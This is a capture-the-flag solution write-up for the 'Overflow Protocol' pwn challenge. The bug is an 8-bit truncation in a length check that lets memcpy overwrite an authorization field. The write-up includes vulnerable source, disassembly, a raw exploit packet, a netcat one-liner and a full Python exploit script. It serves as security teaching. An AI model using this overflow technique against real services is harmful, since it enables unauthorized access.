# Overflow Protocol — Solution

**Category:** Pwn | **Points:** 350 | **Difficulty:** medium | **Type:** DynamicContainer (TCP; participant binary `overflow_protocol`, Linux x86-64 ELF, static-PIE, stripped; organizer source `overflow_protocol.c` is in this folder for reference)

## Flag

Not recorded in our notes. The flag is per-team and dynamic, so run the exploit below against your live instance to get it. The README gives the format as `PCC{64 uppercase hexadecimal characters}`. On success the service prints `[recovery] authorization accepted` and then the flag, which it reads from `/run/challenge/flag`.

---

## Vulnerability / Concept

**Integer-width truncation (8-bit wrap) in a length check → struct overflow into an adjacent field.**

The parser computes how long the payload *should* be as `count * 16`, but stores the result in a `uint8_t`, so it wraps modulo 256. The actual copy uses the full 16-bit `payload_length`. The destination `records[64]` is followed directly by `uint32_t authorization`. A payload longer than 64 bytes spills into `authorization`, and the gate is `authorization == 0x50434321` (`"!CCP"` in memory, i.e. "PCC!" read as a big-endian constant).

### Vulnerable code (`overflow_protocol.c`)

```c
typedef struct {
    unsigned char records[64];   // +0x00
    uint32_t authorization;      // +0x40  <- target
} PacketState;

unsigned char header[8];
read_exact(header, 8);
if (memcmp(header, "PCCP", 4) != 0 || header[4] != 1) reject;   // magic + type 1
unsigned int count     = header[5];
uint16_t payload_length = header[6] | header[7] << 8;            // little-endian
if (payload_length > 128) reject;

uint8_t expected_size = (uint8_t)(count * 16u);   // BUG: 16*16 = 256 -> 0
if (payload_length < expected_size) reject;       // 68 < 0 ? no -> passes

unsigned char payload[128] = {0};
read_exact(payload, payload_length);
memcpy(state.records, payload, payload_length);   // 68 bytes into 64-byte records
if (state.authorization == 0x50434321u) reveal_flag();
```

### The same logic in the stripped binary (capstone disassembly)

```
movzx eax, word [rbp-0x56]     ; payload_length
cmp   eax, 0x80                ; > 128 ?  reject
mov   eax, dword [rbp-0x54]    ; count
shl   eax, 4                   ; count * 16
mov   byte [rbp-0x57], al      ; <-- stored as ONE byte (uint8 truncation)
...
lea   rdi, [rbp-0x48]          ; state.records
lea   rsi, [rbp-0xe0]          ; payload
movzx edx, word [rbp-0x56]     ; full 16-bit length
call  memcpy
lea   rax, [rbp-0x48]
add   rax, 0x40                ; &state.authorization = records + 64
cmp   dword [rax], 0x50434321  ; gate
jne   ...
call  reveal_flag
```

To find this yourself: `objdump -d -M intel overflow_protocol | grep -n 0x50434321`, then read the instructions just before it.

---

## Step-by-step Procedure

1. **Recover the packet format** from the strings and disassembly: an 8-byte header `PCCP` | type (1 byte, must be `0x01`) | count (1 byte) | payload_length (u16 little-endian), followed by `payload_length` raw bytes. The data is **raw binary, not hex text**.
2. **Find the gate.** `cmp dword [records+0x40], 0x50434321` → `authorization` sits **64 bytes** after the start of `records` and must hold `0x50434321`.
3. **Choose the payload length.** You need 64 bytes of filler plus 4 bytes for `authorization` = **68 bytes** (`0x0044`). This is under the 128 limit. Do not go higher: the state struct is only 68 bytes, and more data would smash the saved RBP and return address and crash.
4. **Beat the size check with the wrap.** Choose `count = 16` (`0x10`): `16 * 16 = 256` → as `uint8_t` = **0**, and `68 < 0` is false, so the packet is accepted as "validly framed".
5. **Build the packet:**
   - header: `50 43 43 50 | 01 | 10 | 44 00`
   - payload: `00` × 64 + `21 43 43 50` (`0x50434321` little-endian)
6. **Connect**, read the banner (2 lines), and send the 76 raw bytes. No newline is needed.
7. **Read the reply:** `[recovery] authorization accepted` and then the flag.

---

## Key Insight

> The check is done in 8 bits, but the copy uses 16 bits. `count = 16` makes the "expected size" exactly `256 ≡ 0 (mod 256)`, so the check accepts any length, and `memcpy` writes 4 bytes past `records[64]` into `authorization`.

(The check only gives a *lower* bound, so small counts such as `0`–`4` also pass with 68 bytes. `count = 16` is the intended wrap-around answer.)

---

## Payload / Commands

### Exact packet (76 bytes, hex)

```
50434350011044000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000021434350
```

Broken down:

```
50434350   "PCCP"           magic
01         type = 1
10         count = 16       -> (uint8)(16*16) = 0
4400       payload_length = 68 (LE)
00 x 64    fills records[64]
21434350   authorization = 0x50434321 (LE)
```

### Shell one-liner

```bash
python3 -c "import sys,struct;sys.stdout.buffer.write(b'PCCP'+bytes([1,16])+struct.pack('<H',68)+b'\0'*64+struct.pack('<I',0x50434321))" | nc -q 3 HOST PORT
```

### Python exploit (same as `exploit.py`)

```python
#!/usr/bin/env python3
import socket, struct, sys

HOST = sys.argv[1] if len(sys.argv) > 1 else "localhost"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 8205

s = socket.create_connection((HOST, PORT))
print("[*] Banner:", s.recv(4096).decode().strip())

payload = b"\x00" * 64 + struct.pack("<I", 0x50434321)          # 68 bytes
header  = b"PCCP" + bytes([1, 16]) + struct.pack("<H", len(payload))
s.sendall(header + payload)                                       # 76 raw bytes

print("[+] Response:", s.recv(4096).decode().strip())
s.close()
```

Run: `python3 exploit.py HOST PORT`

---

## Verification

1. **Local test** (Linux/WSL): `python3 -c "<packet one-liner above>" | ./overflow_protocol`.
   - Without `/run/challenge/flag`, our local run printed `[service] recovery material unavailable`. That message comes from inside `reveal_flag()`, which proves the gate was reached.
   - With the file present (`sudo mkdir -p /run/challenge && echo 'PCC{TEST}' | sudo tee /run/challenge/flag`), our local run printed `[recovery] authorization accepted` and then `PCC{TEST}`.
2. **Failure messages tell you what went wrong:**
   - `Packet indexed; no recovery authorization present.`: the packet was accepted, but bytes 64–67 were not `21 43 43 50` (check the endianness and the 64-byte offset).
   - `Packet rejected: truncated record list.`: `count * 16 mod 256` > payload_length.
   - `Packet rejected: invalid signature or type.`: the magic is not `PCCP` or the type is not `01`.
3. **Live:** the flag line is `<PREFIX>{` + 64 uppercase hex + `}`. Submit it on the platform.
